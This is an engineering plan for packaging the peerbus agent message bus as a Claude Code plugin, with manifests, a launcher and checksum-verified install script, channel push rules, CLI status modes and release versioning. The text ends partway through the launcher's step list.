# peerbus v2, plan 4 of 6: the Claude plugin and skills

## Overview

Plans 1-3 (merged) give peerbus every client surface: the broker, the CLI, the cc and generic stdio adapters, SSH signatures, session webhooks and the remote MCP. Using them from Claude Code still takes hand work: download a binary, check it, write a `.mcp.json`, learn which of five receive modes applies and how to switch. This plan packages that:

- **The repository is its own Claude Code plugin marketplace.** `claude plugin marketplace add nnemirovsky/peerbus`, then `claude plugin install peerbus@peerbus`. The marketplace entry points at the release tag, so a new install gets the skills that were released with the binary, never the default branch's HEAD. The plugin runs the cc adapter as its MCP server through a launcher script that finds the binary, checks that its version is the plugin's and refuses with one clear line otherwise. It never downloads anything.
- **Push turns on only where Claude Code registers the channel.** Only the development channel flag turns push on, and only for the entry kind that matches the launch (`plugin:` under the plugin, `server:` outside it). Under the plugin the entry must be the plugin's own id exactly (`plugin:peerbus@peerbus`, `plugin:peerbus@inline` under `--plugin-dir`), which the launcher derives from Claude Code's paths; another marketplace, or no id, drains. `--channels plugin:peerbus@peerbus` from this unlisted marketplace drains instead of acking pushes nobody sees.
- **An install script, run only by the setup skill,** downloads the release binary of the plugin's own version for this OS and arch, verifies it against the release's `checksums.txt` and installs it to `~/.local/bin`.
- **Two skills.** `peerbus` (loads often): learn the session and the mode from `bus_peers` and `status --json`, follow the branch for the mode, apply the usage rules, use the everyday commands. `peerbus-setup` (loads rarely): install, login, a stable session, keys, one Reconnect, modes, webhooks, other agents.
- **Messages outlive restarts.** The setup skill binds a stable session for the project (`peerbus session use NAME`), which the cc adapter already prefers over minting; the usage skill passes that session to every CLI call. A minted session, deleted at exit, is the documented fallback.
- **One canonical instruction text.** `internal/framing` stays the source of the usage rules. `go generate` renders them into the usage skill and into an `AGENTS.md` snippet for other agents; the remote MCP already reads them from framing. A drift test fails when a rendered file is stale.
- **Self-awareness in the CLI.** `peerbus status` reports a `mode` from a fixed vocabulary, decided from classified errors; push sink health; the signing key and pins; the versions of plugin, binary and broker. `peerbus mcp-config` prints the MCP server config for a host, so no skill edits config by hand.
- **One version, released together.** `plugin.json` holds the only copy of the version; the marketplace entry's `ref` is `v` plus it; the release tag must equal it, and the release workflow refuses a tag that does not.

This is plan 4 of 6. It branches from `main` (branch `peerbus-v2-plugin`). Plans 5 and 6 (MCP OAuth, OIDC provider) come later. Nothing here changes the wire protocol or the broker.

## Context (from discovery)

- `internal/framing/framing.go`: `Instructions` (const, the rules sentence by sentence), `InstructionsNoPush` (cc with push off), `RemoteInstructions` (the broker's `/mcp`, `internal/broker/mcp.go`). Users: `internal/adapter/cc.go`, `internal/adapter/generic.go`, `internal/broker/mcp.go`, and the tests `internal/adapter/cc_off_test.go`, `internal/broker/mcp_test.go`, `internal/channel/channel_test.go`. Pinned by `TestInstructions` and `TestRemoteInstructions` in `internal/framing/framing_test.go`.
- `internal/cli/status.go`: `statusReport` with `version`, `problems`, `broker` (`broker_version`, `mismatch` for protocol or version), `identity`, `session` (`sink`, `webhook` as `wire.WebhookInfo` with `state`, `failures`, `last_ok_at`, `last_error`, `disabled_at`, `disabled_reason`, `inactive_reason`), `subscriptions`, `signing` (SSH key, published, accept, provider, sender keys). The human form prints `version mismatch: <text>` under the broker line. Errors are kept only as strings: `statusIdentity` sets `identity.error` on any `WhoAmI` failure (a timeout reads like a refused token); `statusSession` sets `session.error` on a failed `SessionList` and leaves `exists` false (a network blip reads like a missing session); a failed `Info` (a network error, or a v1 broker that answers 404 on `/v2/info`) is "not reachable".
- `internal/cli/cli.go`: the command table `commands()` (`name`, `usage`, `detail`, `summary`), `Handles`, `Usage`; `flagSet` prints only the usage line on `-h`. Some usage lines miss flags (the `login` line has no `--github-api-url`, which `docs/integrations/cli.md` documents). Only `status` takes `--session`; every other command takes the session from `PEERBUS_SESSION` or the directory binding.
- `internal/cli/config.go`, `session.go`: `session use NAME [--dir DIR]` ensures the session and binds the directory (its git top level); `Bindings.Lookup` walks up to the nearest bound ancestor. `cli.Dial` exits the adapter with 2 on a missing broker address or token, before it serves MCP.
- `internal/adapter/cc.go`: the cc adapter uses the resolved session (binding or `PEERBUS_SESSION`) and keeps it; with none it mints a name (`ccMode.mint`), creates it and deletes it at exit (`removeMinted`), so its messages, subscriptions and cursors go with it. With push on it serves no `bus_drain`, and its follower ends for good on `webhook_active` (`follow`, about line 280): after a webhook is set and cleared, nothing pushes and nothing drains until the adapter restarts.
- `internal/version`: `Version = "0.0.0-dev"` unless goreleaser stamps it (`-X .../internal/version.Version={{ .Version }}`, `.goreleaser.yml`). The e2e suite builds without `-ldflags`, so its binary is `0.0.0-dev`. `go install …@vX.Y.Z` is unstamped too. `internal/adapter` does not import `version` yet.
- `cmd/peerbus/main.go`: `dispatchContext`, `printUsage` (client commands plus `serve`, `token`, `audit verify`, `adapter`). `cmd/peerbus/adapter.go`: `adapterRun` calls `cli.Dial`, then decides push once through `adapter.DecidePush(getenv)`.
- `internal/adapter/push.go`: `channelFlags = {"--dangerously-load-development-channels", "--channels"}`; `namesServer` takes `server:<name>` and `plugin:<name>@<any marketplace>`, `<name>` = `PEERBUS_SERVER_NAME` (default `peerbus`). So today `--channels plugin:peerbus@peerbus` turns push on, a plugin adapter pushes for `server:peerbus`, and a `.mcp.json` adapter pushes for `plugin:peerbus@peerbus`. `-p`/`--print` keeps push off. About 15 rows of `internal/adapter/push_test.go` (lines 48-256) and `e2e/push_test.go` (lines 104, 175-177) use `--channels` as the "on" vehicle. The README push table (line 327), `CHANNELS_SCHEMA.md` section 7 (re-check notes) and CLAUDE.md's push invariant describe today's rule.
- `.goreleaser.yml`: archives `formats: binary`, `name_template: "peerbus_{{ .Os }}_{{ .Arch }}"`, so the assets are `peerbus_linux_amd64`, `peerbus_linux_arm64`, `peerbus_darwin_amd64`, `peerbus_darwin_arm64`, `peerbus_windows_amd64.exe`, `peerbus_windows_arm64.exe`, plus `checksums.txt` (sha256, `<hex>  <name>` lines). The latest release on GitHub, `v0.3.0` (v1 protocol), predates this configuration: it has `peerbus_0.3.0_checksums.txt` and no windows assets, so no release with `checksums.txt` exists yet.
- `.github/workflows/release.yml` (goreleaser on `v*` tags), `docker.yml` (image on `v*` tags), `test.yml` (unit matrix ubuntu/macos/windows with the 85% floor on ubuntu, `cross-build`, `e2e` on ubuntu only, `release-config`), `lint.yml` (golangci-lint v2.9.0, gofumpt v0.12.0).
- `.gitattributes` keeps `testdata` byte-exact; nothing else is pinned to LF, so a windows checkout may convert markdown, templates and scripts to CRLF.
- `.gitignore` ignores `/bin/` (the `make build` output).
- Two reference plugins of the owner: `.claude-plugin/plugin.json` (name, version, description, author, homepage, repository, documentationUrl, supportUrl, license, keywords, privacyPolicyUrl) and `marketplace.json` (name, description, owner, `plugins: [{name, source, description}]`), `skills/<name>/SKILL.md` with `name` and `description` frontmatter, scripts under `scripts/`.
- Claude Code 2.1.333 on the development machine. `claude plugin validate <path>` exists (`--strict`, `--json`, `--profile directory`) and takes a marketplace root or a manifest file. `claude plugin install` takes `--scope user|project|local` (default `user`). `claude --plugin-dir <path>` loads a plugin in place for one session. `claude plugin tag` makes `{name}--v{version}` tags; the release does not use it.
- Plugin docs (plugins reference, marketplace reference, MCP, skills, channels, channels reference, read 2026-12-02):
  - A plugin's MCP config is `.mcp.json` at the plugin root or any file `plugin.json` names under `mcpServers`, in the `{"mcpServers": {...}}` shape. `${CLAUDE_PLUGIN_ROOT}`, `${CLAUDE_PLUGIN_DATA}` and `${CLAUDE_PROJECT_DIR}` expand in `command`, `args` and `env`; the server process also gets them in its environment.
  - The server registers as `plugin:<plugin>:<server>` (here `plugin:peerbus:peerbus`); its tools are `mcp__plugin_peerbus_peerbus__bus_*`; a channel event arrives as `<channel source="plugin:peerbus:peerbus">`.
  - **Marketplace file**: `name`, `owner`, `plugins` are required; a top-level `version` (or `metadata.version`) is optional. A plugin entry's `source` is a `./` path or an object; `{"source": "github", "repo": "owner/repo", "ref": "<branch or tag>", "sha": "<40 hex>"}` is a documented form (`ref` and `sha` optional). Unknown keys are ignored at load and warned by `validate`. A marketplace added from a local directory still fetches an entry with a `github` source from GitHub; `--plugin-dir` loads a working tree in place, under the reserved marketplace name `inline`.
  - `version` in `plugin.json` pins installed users to that version until it changes.
  - A plugin's `bin/` directory is put on the Bash tool's `PATH`. This repo's `bin/` is gitignored, so an install from GitHub has none, but a plugin loaded in place from a checkout exposes `bin/peerbus` (a `make build`) to the Bash tool.
  - **Skills**: frontmatter whose YAML does not parse leaves the skill loaded **with no fields set** (no description, so it does not trigger); a plain YAML scalar cannot hold `: `. `allowed-tools` (space-separated, e.g. `Bash(git status *)`) pre-approves tools for the turn that invokes the skill and works for plugin skills; `${CLAUDE_PLUGIN_ROOT}` is substituted in the skill body and in `allowed-tools` Bash rules, not in the Bash tool's environment. The listing truncates `description` (with `when_to_use`) at 1,536 characters.
  - **A stdio plugin server whose first connection fails** (the process exits): interactive, `/mcp` marks it `failed` and offers **Reconnect**; `claude mcp list` shows `✘ Failed to connect`; with `-p` the run continues without its tools. Claude is told which server failed only when tool search is on. New sessions skip a plugin stdio server for 15 minutes after a failure (`Skipping connection (recent failure cached; retries automatically in 15 min, or edit the plugin config to retry now)`); `/mcp` Reconnect retries at once. The server's stderr goes to the debug log (`claude --debug`, `~/.claude/debug/<session-id>.txt`).
  - **Channels**: `--dangerously-load-development-channels` takes `server:<name>` for a bare `.mcp.json` server and `plugin:<name>@<marketplace>` for a plugin; it shows a full-screen dialog whose only choices are "I am using this for local development" and "Exit" (quits). It is ignored with `-p` and in the Agent SDK. "A channel published to your own marketplace still needs `--dangerously-load-development-channels` to run, since it isn't on the approved allowlist." `--channels plugin:peerbus@peerbus` registers only where an organization's `allowedChannelPlugins` lists it; otherwise "Claude Code starts normally but the channel doesn't register" and drops every push silently. `channelsEnabled` policy applies to both flags.
- Codex config reference: `mcp_servers.<id>.env` sets variables; `mcp_servers.<id>.env_vars` is a list of "additional environment variables to whitelist for an MCP stdio server", so a stdio server does not inherit the user's `PEERBUS_*` or `SSH_AUTH_SOCK` by default.

## Development Approach

- **testing approach**: Regular (code first, then tests in the same task)
- **Validation cadence:** per task `go build ./...`, `go vet -tags e2e ./...` and `go test -race -count=1` on the touched packages (the task's last box names the command); per chunk the full gate: `gofumpt -l .`, `go vet -tags e2e ./...`, `GOTOOLCHAIN=go1.26.0 golangci-lint run ./...`, `go test -race -count=1 ./...`, `make e2e`, `make cross`. Chunks: **A** = tasks 1-6 (rules, push and CLI self-awareness), **B** = tasks 7-11 (the plugin), **C** = tasks 12-14 (release, docs, acceptance); Task 15, the final documentation pass, follows the chunk C gate. Keep the CI coverage floor of 85% (the total is about 93%).
- One commit per task with the subject on its `Commit:` line. No `Co-Authored-By`, no `Signed-off-by`, never override the git identity, never `git add -f`.
- Public repo rule: neutral names only (`alice`, `bob`, `example-org`, `broker.example`, `hooks.example`, the topic `conflict/widgets/12+15`), `<checkout>` for the repository's local path, no home paths in the plan, docs or recorded check results. The plugin's `author` is the GitHub handle that is already in every repository URL, not a person's name. The private design brief is context only and is not copied into the repo.
- Follow `CLAUDE.md`'s invariants. In particular: `PEERBUS_PUSH` never goes in an MCP config's `env` block (the cc push invariant); the launcher writes nothing to stdout (it is the MCP stream); a stored token is never printed; nothing here changes when the adapter attaches or acks once push is decided. Task 2 narrows when push is decided on, which is the safe direction (the worst case is a drain where a push was wanted).
- **CRITICAL: update this plan file when scope changes during implementation**

## Testing Strategy

- **Unit tests** for every new function, table-driven, success and error paths: the push rule (development flag only, entry kind per launch), version states and the mode table from constructed reports, the `status --json` field contract (filled and empty), `mcp-config` output per host (golden), `cli.Commands()` against the real flag sets, the generator's rendering and drift, manifest agreement.
- **Shell scripts** are tested by running them from the unit suite, so they run on the ubuntu and macos runners (macOS `/bin/sh` and BSD `sed`), skipped on windows: the install script against a fake release server (`httptest` on 127.0.0.1, a fake `uname` on `PATH`), the launcher with fake binaries on `PATH`, in the install dirs and in `PEERBUS_BIN`.
- **Drift tests**: rendered files equal what the generator writes now; every command, verb, flag, `bus_*` tool, script and `PEERBUS_*` variable the skills and the snippet name exists; no runnable line in a skill starts with a bare `peerbus`.
- **e2e**: the real binary behind the launcher (`status --json`, and `adapter --adapter=cc` serving MCP to the `mcptest` host against a real broker); the push cases moved to the development flag.
- **Hand checks** in the acceptance task: `claude plugin validate`, the plugin installed from a scratch marketplace and loaded with `--plugin-dir`, driven by `claude -p`, `allowed-tools`, the failure effect (not logged in, and no binary), the install script against GitHub.

## Progress Tracking

- mark completed items with `[x]` immediately when done
- add newly discovered tasks with ➕ prefix, blockers with ⚠️ prefix
- keep this plan in sync with the work

## Solution Overview

1. **The repo root is the plugin root and the marketplace.** `.claude-plugin/plugin.json` and `.claude-plugin/marketplace.json` (both named `peerbus`). The marketplace entry's source is `{"source": "github", "repo": "nnemirovsky/peerbus", "ref": "vX.Y.Z"}`, the last release, so installs and updates take the tagged tree. Skills in `skills/`, scripts in `scripts/`. The MCP config is a static `.claude-plugin/mcp.json`, named by `plugin.json`'s `mcpServers`, **not** a root `.mcp.json`: a root `.mcp.json` would also be the project MCP config of every Claude Code session opened in a checkout, where `${CLAUDE_PLUGIN_ROOT}` does not expand, so contributors would be asked to approve a server that cannot start.
2. **Push only where the channel registers.** `--dangerously-load-development-channels` is the only flag that turns push on; the entry must be exactly `plugin:<id>` when the adapter runs under the plugin (`PEERBUS_PLUGIN_VERSION`, set by the launcher; `<id>` = `PEERBUS_PLUGIN_ID`, the plugin's own `<plugin>@<marketplace>`, which the launcher derives; unset or malformed means push off) and `server:<name>` otherwise. `PEERBUS_PUSH` still wins.
3. **The launcher is the only way the plugin starts the binary.** `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" adapter --adapter=cc`. It reads the plugin version from `plugin.json` next to it, finds the binary (`PEERBUS_BIN`, then the install dirs, then `PATH`), compares `peerbus --version`, and `exec`s it with `PEERBUS_PLUGIN_VERSION` exported, and `PEERBUS_PLUGIN_ID` (`<plugin>@<marketplace>`, from Claude Code's cache path or, under `--plugin-dir`, `<plugin>@inline`) when it can tell. A missing or other-version binary is one stderr line pointing at `/peerbus:peerbus-setup` and exit 1; a `0.0.0-dev` binary gets a stderr note and runs. The skills call the CLI through the same launcher, always as `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" …`, so `status` knows it runs under the plugin and a stale binary is caught the same way.
4. **The binary arrives only through the install script**, and only when the setup skill runs it. It verifies SHA-256 against `checksums.txt` of the same release, checks the installed binary's `--version`, and installs atomically. POSIX sh for linux and darwin; windows gets documented manual steps (no PowerShell script: it would need its own test harness on windows for a few lines the README can carry).
5. **The CLI tells the skill where things stand.** `status` adds `mode` (`setup-needed`, `broker-unreachable`, `broker-incompatible`, `no-session`, `webhook`, `cc-push`, `cc-drain`, `follow`, `pull`), decided from classified errors (a refused token, an incompatible broker, a failed lookup), the broker's view of the session's sink and `PEERBUS_PLUGIN_VERSION`; a `versions` object for plugin, binary and broker; webhook health in the human form; a pins summary. `mcp-config claude|codex|stdio|remote` prints a server config. Every mode change is an existing CLI command (`session use`, `webhook set|clear`, `pull --follow`), a `/mcp` Reconnect or a relaunch of Claude Code; the skill handles only what needs the harness (creating a webhook task in T3 Code).
6. **The rules have one source.** `framing.Preamble` and `framing.Rules()` make up `Instructions` byte for byte as today. `internal/claudeplugin` renders them into the marked region of `skills/peerbus/SKILL.md` and into `docs/integrations/agents-snippet.md`. `go generate ./internal/claudeplugin` writes; `TestRenderedFilesAreCurrent` compares.
7. **One version.** `plugin.json` holds it; `marketplace.json`'s entry `ref` is `v` + it (unit test, at all times); the tag `vX.Y.Z` must equal it (`gen -check-tag` in the release and docker workflows), and goreleaser stamps the binary with it.

## Technical Details

### File layout

```
.claude-plugin/plugin.json             hand-edited; the only copy of the version
.claude-plugin/marketplace.json        hand-edited; its entry's ref is v<plugin.json version>
.claude-plugin/mcp.json                hand-edited, static, no env
skills/peerbus/SKILL.md                usage skill; the rules region is RENDERED
skills/peerbus-setup/SKILL.md          setup skill, hand-written
scripts/peerbus                        launcher, POSIX sh, git mode 100755
scripts/install.sh                     installer, POSIX sh, git mode 100755
docs/integrations/agents-snippet.md    RENDERED from internal/claudeplugin/agents-snippet.md.tmpl
docs/integrations/claude-plugin.md     guide, hand-written
internal/claudeplugin/                 package claudeplugin: manifests, rendering, the tag check, the launcher and install-script tests
internal/claudeplugin/doc.go           //go:generate go run ./gen -root ../..
internal/claudeplugin/gen/main.go      package main: write (default) | -check-tag TAG
internal/claudeplugin/agents-snippet.md.tmpl (embedded)
```

The package is `claudeplugin`, not `plugin`, so it does not shadow the standard library package.

Import graph: `framing` ← `claudeplugin` ← `claudeplugin/gen`; no other non-test package imports `claudeplugin` (the tests of `cmd/peerbus`, `cli` and `e2e` do, for its path constants and `ReadManifests`; names nothing outside uses are unexported: `check`, `pluginName`, `repo`, `mcpConfig`). New edge: `version` ← `adapter` (for `version.EnvPluginVersion` and `version.EnvPluginID`). `cmd/peerbus/skills_test.go` imports `internal/cli` and `internal/mcp` (test only).

The scripts are committed with mode 100755 (`git update-index --chmod=+x`) so a person can run them directly; nothing depends on it, because the MCP config and the skills run them through `sh`.

`.gitattributes` gains `scripts/* text eol=lf`, `skills/** text eol=lf`, `.claude-plugin/* text eol=lf`, `docs/integrations/agents-snippet.md text eol=lf`, `internal/claudeplugin/*.tmpl text eol=lf`: the scripts must stay LF for `sh`, and the drift test compares the rendered bytes, made from the embedded template, on the windows runner too.

### Manifests

`.claude-plugin/plugin.json` (the `name` and `version` lines are one line each of exactly this shape; the launcher reads both and the installer the version with `sed`, and a unit test pins that):

```json
{
  "name": "peerbus",
  "version": "0.4.0",
  "description": "Durable message bus for agents: the peerbus MCP server (channel push or drain) and skills to send, receive, sign and set it up",
  "author": {
    "name": "nnemirovsky",
    "url": "https://github.com/nnemirovsky"
  },
  "homepage": "https://github.com/nnemirovsky/peerbus",
  "repository": "https://github.com/nnemirovsky/peerbus",
  "documentationUrl": "https://github.com/nnemirovsky/peerbus#readme",
  "supportUrl": "https://github.com/nnemirovsky/peerbus/issues",
  "license": "MIT",
  "keywords": ["mcp", "message-bus", "agents", "channel", "pubsub", "webhook"],
  "privacyPolicyUrl": "https://github.com/nnemirovsky/peerbus/blob/main/PRIVACY.md",
  "mcpServers": "./.claude-plugin/mcp.json"
}
```

`0.4.0` is the next release (the latest tag is `v0.3.0`); the release commit sets whatever the owner tags. No `channels` entry: it exists to prompt for channel configuration, and peerbus has none (configuration is `peerbus login`); the official channel plugins do not declare it either. No `userConfig`, no `engines`, no `network` (older Claude Code versions reject or strip unknown keys).

`.claude-plugin/marketplace.json` (no top-level `version`: the docs do not require it, and it would be a second copy):

```json
{
  "name": "peerbus",
  "description": "The peerbus plugin: a durable message bus for agents",
  "owner": {
    "name": "nnemirovsky"
  },
  "plugins": [
    {
      "name": "peerbus",
      "source": {
        "source": "github",
        "repo": "nnemirovsky/peerbus",
        "ref": "v0.4.0"
      },
      "description": "Durable message bus for agents: the peerbus MCP server (channel push or drain) and skills to send, receive, sign and set it up"
    }
  ]
}
```

- `ref` is always `v` + the `plugin.json` version (`TestManifestsAgree`), so `claude plugin install` and `claude plugin update` fetch the tagged commit: its skills name only commands, flags and `status` fields the released binary has. Between releases the default branch's skills may run ahead; nobody installs them. No `sha`: the release commit cannot name its own hash, and release tags are never moved.
- The release commit sets `ref` to a tag that does not exist yet: between the merge and the tag push a new install fails to fetch. The release procedure tags right away.
- Local development does not use the marketplace (`claude plugin marketplace add <checkout>` would still fetch the tag from GitHub): `claude --plugin-dir <checkout>` loads the working tree in place, as the plugin `peerbus@inline`.

`.claude-plugin/mcp.json` (static, hand-written):

```json
{
  "mcpServers": {
    "peerbus": {
      "command": "sh",
      "args": ["${CLAUDE_PLUGIN_ROOT}/scripts/peerbus", "adapter", "--adapter=cc"]
    }
  }
}
```

- The server key is `peerbus`, the plugin's name too. Push detection under the plugin does not use the server key: the entry must equal `plugin:` + `PEERBUS_PLUGIN_ID` (the plugin's name and the marketplace it came from), so `PEERBUS_SERVER_NAME` plays no part.
- No `env`: the launcher reads the version from `plugin.json` next to it and exports `PEERBUS_PLUGIN_VERSION` itself (it must anyway, for the skills' Bash calls), and derives `PEERBUS_PLUGIN_ID` from Claude Code's paths, so there is one source and nothing to render. (A `${…}` in `env` could not hold the marketplace anyway: Claude Code expands no variable that names it.)
- `command: sh` rather than the script itself: it runs whether or not the executable bit survived, and on windows wherever Claude Code's Git for Windows `sh` is on `PATH` (unverified, see Post-Completion). The launcher `exec`s the binary, so the adapter's parent is Claude Code itself and push detection sees the same tree as today.
- **`PEERBUS_PUSH` is never written here** (the cc push invariant: Claude Code starts this server in every session, channel or not). `TestMCPConfig` fails on any `env` block.

### Push: the development flag only, and the entry kind of the launch

Code change (Task 2) in `internal/adapter/push.go`:

- `channelFlags` becomes `--dangerously-load-development-channels` alone. `--channels` is still scanned, into `flagScan.channels` (the set of `entryMatch` values its entries gave; the development flag's go into `flagScan.dev`), so the decision has a reason: "`--channels` names the server, but only --dangerously-load-development-channels turns push on; where an organization allowlist registers the plugin, start with PEERBUS_PUSH=1". A process that is not Claude Code and carries only `--channels` is looked through, not a stop.
- `decidePush` reads `version.EnvPluginVersion` (`PEERBUS_PLUGIN_VERSION`, which only the launcher sets). Set: the adapter runs under the plugin, and an entry names it only as `plugin:<id>` exactly, `<id>` being `version.EnvPluginID` (`PEERBUS_PLUGIN_ID`, `<plugin>@<marketplace>`, also set by the launcher: `peerbus@peerbus` from this marketplace, `peerbus@inline` under `--plugin-dir`, `peerbus@<fork>` from a fork's). An entry with the plugin's name and another marketplace (a typo, a fork's marketplace, a second copy of the plugin) gives the reason "the channel flag on pid N names the plugin peerbus from another marketplace; this adapter is the plugin <id>": Claude Code registers that channel for another plugin, not this one, and drops this adapter's pushes. `PEERBUS_PLUGIN_ID` unset or empty under the plugin is push off with the reason "this adapter runs under the plugin, but PEERBUS_PLUGIN_ID is unset: …; start with PEERBUS_PUSH=1 to push anyway", decided before the process walk; a value that is not `<name>@<marketplace>` (two non-empty parts, no second `@`, no whitespace, `:` or `,`) is push off with "PEERBUS_PLUGIN_ID is not <plugin>@<marketplace>"; neither reason repeats the value. Without `PEERBUS_PLUGIN_VERSION`, `PEERBUS_PLUGIN_ID` is not read. Unset: only as `server:<name>`. An entry of the other kind gives the reason "`server:peerbus` names a .mcp.json server; this adapter runs under the plugin" or the converse. Claude Code registers `server:` entries only for `.mcp.json` servers and `plugin:` entries only for the plugin of that id, so the rule makes the adapter push exactly when Claude Code listens, and a plugin adapter and a `.mcp.json` adapter in one session never both push. The start log's push line carries `plugin_version` and, under the plugin, `plugin_id`.
- An explicit `PEERBUS_PUSH` always wins (unchanged). `-p`/`--print` keeps push off (unchanged).
- `version.EnvPluginVersion = "PEERBUS_PLUGIN_VERSION"` and `version.EnvPluginID = "PEERBUS_PLUGIN_ID"` live in `internal/version` because both `cli` and `adapter` read the first, the launcher sets both, and `adapter` does not import `cli`. Both read them through `version.Plugin`, which trims them, so a blank value is unset for `status` and for the adapter alike. `version.EnvServerName` (`PEERBUS_SERVER_NAME`) and `version.DefaultServerName` (`peerbus`) sit next to them for the same reason (`adapter` and `mcp-config` read them). `decidePush` reads the plugin variables once and returns the version and, when it is a valid `<plugin>@<marketplace>`, the id in `PushDecision` (`PluginVersion`, `PluginID`); the start log logs those, so a malformed id is never repeated. (Review fix: `status` read the version untrimmed, the adapter re-read and logged the raw id, and `cli` kept its own copy of the server name constants.)
- Not in scope: reading a local managed-settings `channelsEnabled: false` (a server-managed or unreadable setting would be unknown anyway).

What the docs and skills say:

| Launch | Push |
| --- | --- |
| `claude --dangerously-load-development-channels plugin:peerbus@peerbus` (interactive; the dialog's "Exit" quits) | on: the documented way, since peerbus is not on Anthropic's channel allowlist |
| `claude --dangerously-load-development-channels plugin:peerbus@example-org` with `peerbus@peerbus` installed (a typo, a fork's marketplace) | off: that entry names another plugin, and Claude Code registers no channel for this one |
| `claude --plugin-dir <checkout> --dangerously-load-development-channels plugin:peerbus@inline` | on (the launcher derives `peerbus@inline`); `plugin:peerbus@peerbus` with `--plugin-dir` is off |
| `claude --dangerously-load-development-channels server:peerbus` | off for the plugin's adapter (that entry names a `.mcp.json` server); on for a `.mcp.json` adapter |
| `claude --channels plugin:peerbus@peerbus` | off: `bus_drain`, nothing acked. Where the organization's `allowedChannelPlugins` lists `peerbus@peerbus`, add `PEERBUS_PUSH=1` on the launch |
| `PEERBUS_PUSH=1 claude …` (on the launch, never in a config) | on. Known limit: the variable is inherited, so a `claude -p` started from that session's Bash tool also starts the plugin adapter with push forced on, and its pushes are lost; an explicit value always wins |
| plain `claude`, `claude -p`, the Agent SDK | off: `bus_drain` |

### Where the adapter runs: scope and duplicates

- `claude plugin install` defaults to **user scope**: the plugin's adapter starts in every Claude Code session on the machine, in every project. A session in a directory without a binding mints a session on the broker and shows up in other users' `peers` until it exits (up to the session TTL, 30 days by default, when the delete at exit is lost). While the user is not logged in, every session shows a failed server.
- `--scope project` (the project's shared `.claude/settings.json`) or `--scope local` installs it for one project only. The guide and the setup skill's Install section offer both.
- A hand-written `.mcp.json` `peerbus` server next to the plugin runs a second cc adapter, on the same session when the directory is bound, and two drains of one session compete. Moving to the plugin means removing that entry. `mcp-config claude` prints a stderr note: "not needed with the plugin; two servers named peerbus would both run". Thanks to the entry-kind rule at most one of them pushes.

### Sessions under the plugin

- **Stable session (the default the setup skill sets up).** `peerbus session use NAME` in the project binds its git top level. The cc adapter resolves the binding at start (`cli.Dial`), ensures that session and never deletes it, so messages, subscriptions and cursors outlive restarts of Claude Code.
- **The usage skill passes the session to every CLI call.** It takes the session part of `self` from `bus_peers` (or, without the tool, `session.name` from `status --json`) and passes it to every command that uses one: the read-only `peers` as `sh "${CLAUDE_PLUGIN_ROOT}/scripts/peerbus" peers --session <session>` (`peers` gained `--session` for this), and `send`, `subscribe`, `unsubscribe` and `pull` with `PEERBUS_SESSION=<session>` in front; `topic list`, `message get` and `verify` use no session. `status` runs as the exact `status --json` from the project directory (it reads the binding `session use` made) and the skill checks its `session.name` against `self`; when they differ (a minted session with no binding, or another directory) it runs `status --json --session <session>`, which is not pre-approved and prompts. A `cd` in the Bash tool, or the minted fallback, then cannot point a command at another session. When a `bus_*` tool does the job, the skill prefers it: it acts as the adapter's own session.
- **Minted fallback (no binding).** The adapter mints a name per run and deletes the session at exit (`removeMinted`). Loss window, stated in both skills: what reached the session after the last drain (push off) or was not yet pushed (push on), its subscriptions and its cursors go with it at exit; a direct message sent to the name afterwards fails at the sender with `unknown_recipient`.
- A binding, login or key change takes effect at the adapter's next start: `/mcp` Reconnect of `plugin:peerbus:peerbus`, or a restart of Claude Code. A change of the environment Claude Code was started with (`PEERBUS_PUSH`, `PEERBUS_SSH_KEY`, `PEERBUS_ACCEPT`) needs a relaunch.

### What happens when the server cannot start

Two ways to fail at start, with the same effect: the launcher exits 1 with one `peerbus plugin: …` line (no binary, another version), or the adapter exits 2 with one `peerbus: adapter: …` line (no broker address, no token, a bad setting: `cli.Dial` runs before MCP is served). Claude Code then:

- interactive: shows `plugin:peerbus:peerbus` as `failed` in `/mcp` (Reconnect retries); no `bus_*` tools in the session; Claude is told about the failure only when tool search is on;
- `claude -p`: runs without the tools (with tool search on, Claude is told the server failed); `claude mcp list` shows `plugin:peerbus:peerbus: sh <config dir>/plugins/cache/<marketplace>/peerbus/<version>/scripts/peerbus adapter --adapter=cc - ✘ Failed to connect — CONNECTION_CLOSED: Connection closed` (checked in Task 14);
- later sessions within 15 minutes skip the server, in any project: no process is started and the debug file has no line about it (no `Skipping connection` text with `-p`). The skip is stored in `<config dir>/mcp-needs-auth-cache.json` under the key `plugin:peerbus:peerbus` as `{timestamp, id}`; it applies only while `id` matches the server's current config, so another install path (another marketplace, `--plugin-dir`) starts the server again and replaces the entry. `/mcp` Reconnect, or editing the plugin config, retries sooner; `claude mcp list` ignores the skip and a successful start there clears it (checked in Task 14);
- the stderr line is in the debug log (`claude --debug`, `--debug-file FILE`) as `[ERROR] "MCP server \"plugin:peerbus:peerbus\" Server stderr: …"`, followed by `Connection failed (CONNECTION_CLOSED): Connection closed`. Claude Code 2.1.333 restarts a stdio server that closes before `initialize` once (`version negotiation probe closed the stdio server …; respawning pinned legacy`), so the launcher or adapter runs twice and its line appears twice.

So a first-time user fails twice if the order is wrong: no binary, then no login. The usage skill does not rely on the tools: it runs `status` through the launcher, which prints the launcher's line or a `setup-needed` mode, and branches to the setup skill. The setup skill orders its steps install, log in, bind the session, signing, and **one** `/mcp` Reconnect at the end, and says plainly that the server stays failed until the user is logged in. The acceptance task confirms both failures on the development machine.

### Launcher (`scripts/peerbus`)

POSIX sh, `set -eu`. Writes nothing to stdout itself. Every message starts with `peerbus plugin: `. Its own variables are lower case (`plugin_version`, `binary_version`, `bin`, …). Three shell functions are shared with `scripts/install.sh` as identical text, comment included, which `TestScriptsShareFunctions` checks: `is_abs` (the path check), `manifest_version` (the version-line `sed` of step 1) and `installed` (the install directory search of step 2: `PEERBUS_INSTALL_DIR`, then `~/.local/bin`, `peerbus` before `peerbus.exe` in each), so the install script's notes cannot drift from what the launcher does. (Review fix: the search loop and the `sed` were hand copies that nothing pinned.)

1. Plugin version: the `version` of `<root>/.claude-plugin/plugin.json`, `root` being the directory above the script (`CDPATH= cd -- "$(dirname -- "$0")/.." && pwd -P`), read with `sed -n 's/^  "version": "\([^"]*\)",$/\1/p'`. Always read, never taken from the environment; exported as `PEERBUS_PLUGIN_VERSION`, replacing any inherited value.
